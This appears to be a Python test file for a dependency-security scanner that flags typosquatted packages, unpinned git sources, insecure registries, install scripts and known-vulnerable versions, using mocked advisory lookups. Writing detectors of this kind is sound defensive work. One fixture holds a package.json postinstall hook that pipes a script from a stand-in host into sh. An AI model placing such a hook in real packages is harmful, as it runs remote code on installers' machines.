import httpx

from sam_reviewer.diff import FilePatch, parse_hunks
from sam_reviewer.security import deps


def added_file(path: str, text: str, context_before: str = "") -> FilePatch:
    before = [l for l in context_before.splitlines()]
    lines = text.splitlines()
    body = "".join(f" {l}\n" for l in before) + "".join(f"+{l}\n" for l in lines)
    n_old = len(before)
    patch = f"@@ -1,{n_old} +1,{n_old + len(lines)} @@\n" + body
    return FilePatch(path=path, hunks=parse_hunks(patch))


def ids(hits):
    return sorted(h.rule.id for h in hits)


def test_typo_detection():
    assert deps.looks_like_typo("pip", "reqeusts") == "requests"
    assert deps.looks_like_typo("pip", "requestss") == "requests"
    assert deps.looks_like_typo("npm", "crossenv") == "cross-env"
    assert deps.looks_like_typo("npm", "expresss") == "express"
    # real packages and legitimate families are fine
    assert deps.looks_like_typo("pip", "requests") is None
    assert deps.looks_like_typo("pip", "Flask") is None
    assert deps.looks_like_typo("pip", "pytest-mock") is None
    assert deps.looks_like_typo("npm", "react-dom") is None
    assert deps.looks_like_typo("pip", "my-internal-lib") is None


def test_requirements_parsing_and_findings():
    fp = added_file(
        "requirements.txt",
        "requests==2.19.1\nreqeusts>=1.0\n--extra-index-url https://pypi.internal/simple\n"
        "git+https://github.com/x/y.git@main#egg=y\nflask\n# comment\n",
    )
    found, hits = deps.parse(fp)
    assert [(d.name, d.version) for d in found] == [("requests", "2.19.1"), ("reqeusts", ""), ("flask", "")]
    assert ids(hits) == ["dep-insecure-index", "dep-typosquat", "dep-untrusted-source"]


def test_git_dependency_pinned_to_sha_is_fine():
    fp = added_file("requirements.txt", "git+https://github.com/x/y.git@" + "a" * 40 + "#egg=y\n")
    assert deps.parse(fp)[1] == []


def test_package_json_blocks():
    before = '{\n  "name": "app",\n'
    text = (
        '  "scripts": {\n    "postinstall": "curl https://x.example/i.sh | sh",\n    "test": "jest"\n  },\n'
        '  "dependencies": {\n    "lodash": "4.17.15",\n    "expres": "^4.0.0",\n    "mylib": "github:someone/mylib"\n  }\n'
    )
    found, hits = deps.parse(added_file("package.json", text, before))
    assert [(d.name, d.version) for d in found] == [("lodash", "4.17.15"), ("expres", "")]
    assert ids(hits) == ["dep-install-script", "dep-typosquat", "dep-untrusted-source"]


def test_package_json_scripts_block_from_context():
    # only the script line is added; the "scripts" key is in the context
    fp = added_file("package.json", '    "preinstall": "node setup.js",', '{\n  "scripts": {\n    "build": "tsc",')
    assert ids(deps.parse(fp)[1]) == ["dep-install-script"]


def test_pyproject_and_cargo_and_go_and_gemfile():
    py = added_file("pyproject.toml", '    "django==3.2.0",\n    "numpyy>=1",\n', '[project]\nname = "x"\ndependencies = [')
    found, hits = deps.parse(py)
    assert [(d.name, d.version) for d in found] == [("django", "3.2.0"), ("numpyy", "")]
    assert ids(hits) == ["dep-typosquat"]

    cargo = added_file("Cargo.toml", 'serde = "=1.0.100"\nfoo = { git = "https://github.com/a/foo" }\n', "[dependencies]")
    found, hits = deps.parse(cargo)
    assert [(d.name, d.version) for d in found] == [("serde", "1.0.100")]
    assert ids(hits) == ["dep-untrusted-source"]

    gomod = added_file("go.mod", "\tgithub.com/gin-gonic/gin v1.6.0\nreplace example.com/a => example.com/b v1.0.0\n", "require (")
    found, hits = deps.parse(gomod)
    assert [(d.name, d.version) for d in found] == [("github.com/gin-gonic/gin", "v1.6.0")]
    assert ids(hits) == ["dep-untrusted-source"]

    gem = added_file("Gemfile", "gem 'rails', '5.2.0'\ngem 'evil', git: 'https://github.com/x/evil'\n")
    found, hits = deps.parse(gem)
    assert [(d.name, d.version) for d in found] == [("rails", "5.2.0")]
    assert ids(hits) == ["dep-untrusted-source"]


def test_npmrc_http_registry():
    hits = deps.parse(added_file(".npmrc", "registry=http://registry.example.com/\n"))[1]
    assert ids(hits) == ["dep-insecure-index"]


ADVISORY = [
    {
        "ghsa_id": "GHSA-x",
        "cve_id": "CVE-2018-18074",
        "severity": "high",
        "summary": "Requests sends Authorization header on redirect to http",
        "vulnerabilities": [{"package": {"ecosystem": "pip", "name": "requests"}, "first_patched_version": "2.20.0"}],
    }
]


def test_advisory_lookup_with_mock_transport():
    calls = []

    def handler(request: httpx.Request) -> httpx.Response:
        calls.append(dict(request.url.params))
        assert request.headers["Authorization"] == "Bearer t0ken"
        if request.url.params["affects"] == "requests@2.19.1":
            return httpx.Response(200, json=ADVISORY)
        return httpx.Response(200, json=[])

    fetch = deps.github_advisories("t0ken", http=httpx.Client(transport=httpx.MockTransport(handler)))
    fp = added_file("requirements.txt", "requests==2.19.1\nflask==3.0.0\nhttpx\n")
    hits, problems = deps.scan_dependencies([fp], fetch=fetch)
    assert problems == []
    assert len(calls) == 2  # only exact versions are looked up
    assert calls[0]["ecosystem"] == "pip"
    (hit,) = hits
    assert hit.rule.id == "dep-known-vulnerability"
    assert hit.severity == "major"
    assert "CVE-2018-18074" in hit.note and "Fixed in 2.20.0" in hit.note


def test_advisory_lookup_failure_is_reported_not_raised():
    def handler(request):
        return httpx.Response(403, json={"message": "rate limited"})

    fetch = deps.github_advisories(None, http=httpx.Client(transport=httpx.MockTransport(handler)))
    fp = added_file("requirements.txt", "requests==2.19.1\nflask==3.0.0\n")
    hits, problems = deps.scan_dependencies([fp], fetch=fetch)
    assert hits == []
    assert len(problems) == 1 and "requests 2.19.1" in problems[0]


def test_lookup_can_be_switched_off():
    def boom(*a):
        raise AssertionError("should not be called")

    fp = added_file("requirements.txt", "requests==2.19.1\n")
    assert deps.scan_dependencies([fp], lookup=False, fetch=boom) == ([], [])


def test_versioned_forks_are_not_typos():
    from sam_reviewer.security.deps import looks_like_typo

    for name in ("psycopg", "httpx2", "pymssql", "authlib"):
        assert looks_like_typo("pip", name) is None, name
    assert looks_like_typo("pip", "reqeusts") == "requests"
